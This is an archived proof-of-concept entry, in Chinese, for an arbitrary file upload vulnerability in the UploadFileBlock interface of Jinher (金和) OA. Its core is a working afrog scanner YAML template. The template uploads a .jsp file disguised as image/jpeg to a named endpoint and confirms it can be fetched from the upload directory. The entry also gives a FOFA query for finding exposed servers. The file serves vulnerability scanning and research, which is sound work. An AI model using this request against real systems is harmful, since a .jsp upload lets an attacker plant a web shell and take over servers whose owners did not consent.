---
title: 'jinher-uploadfileblock-fileupload: 金和OA UploadFileBlock接口任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 金和
product: jinher
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinher-uploadfileblock-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/_ywYLiB35lAqOQ62kSwOWVPVY-eM-PLinHywUXBvRCAndkFJMzzQiaoaA9-47Jy2mdgWmQk6_dVlq_btxhe12uvVz9jZswdghRetF0gToTlvqGOfNuf6bAAJH_hlWm0jGw
references:
- https://cn-sec.com/archives/2469765.html
- https://blog.csdn.net/qq_36618918/article/details/135480731
- https://github.com/adysec/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA_jc6_ntko-upload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/2301_80127209/article/details/140049021
- https://blog.csdn.net/jjjj1029056414/article/details/135614651
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA_upload_json.asp%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-4954.html
---

# jinher-uploadfileblock-fileupload: 金和OA UploadFileBlock接口任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_ywYLiB35lAqOQ62kSwOWVPVY-eM-PLinHywUXBvRCAndkFJMzzQiaoaA9-47Jy2mdgWmQk6_dVlq_btxhe12uvVz9jZswdghRetF0gToTlvqGOfNuf6bAAJH_hlWm0jGw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jinher
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

金和OA UploadFileBlock接口任意文件上传fofa: app="金和网络-金和OA"||body="/jc6/platform/sys/login"

## PoC

```yaml
id: jinher-uploadfileblock-fileupload

info:
  name: 金和OA UploadFileBlock接口任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |-
    金和OA UploadFileBlock接口任意文件上传
    fofa: app="金和网络-金和OA"||body="/jc6/platform/sys/login"
  reference:
    - https://www.exploit-db.com/exploits/45732
  tags: jinher,fileupload,oa
  created: 2024/02/28

set:
  randstr: randomLowercase(6)
  randbody: randomLowercase(32)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /jc6/JHSoft.WCF/Attachment/UploadFileBlock
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"filename\";filename=\"{{randstr}}.jsp\"\r\n\
        Content-Type: image/jpeg\r\n\
        \r\n\
        {{randbody}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'fileObj') && response.body.bcontains(b'realUrl')
  r1:
    request:
      method: GET
      path: /jc6/upload/{{randstr}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_jinher-uploadfileblock-fileupload-金和oa-uploadfileblock接口任意文件上传.yaml`](../../pocs/2025/2025_jinher-uploadfileblock-fileupload-金和oa-uploadfileblock接口任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinher-uploadfileblock-fileupload.yaml
- https://cn-sec.com/archives/2469765.html
- https://blog.csdn.net/qq_36618918/article/details/135480731
- https://github.com/adysec/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA_jc6_ntko-upload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/2301_80127209/article/details/140049021
- https://blog.csdn.net/jjjj1029056414/article/details/135614651
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA_upload_json.asp%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-4954.html
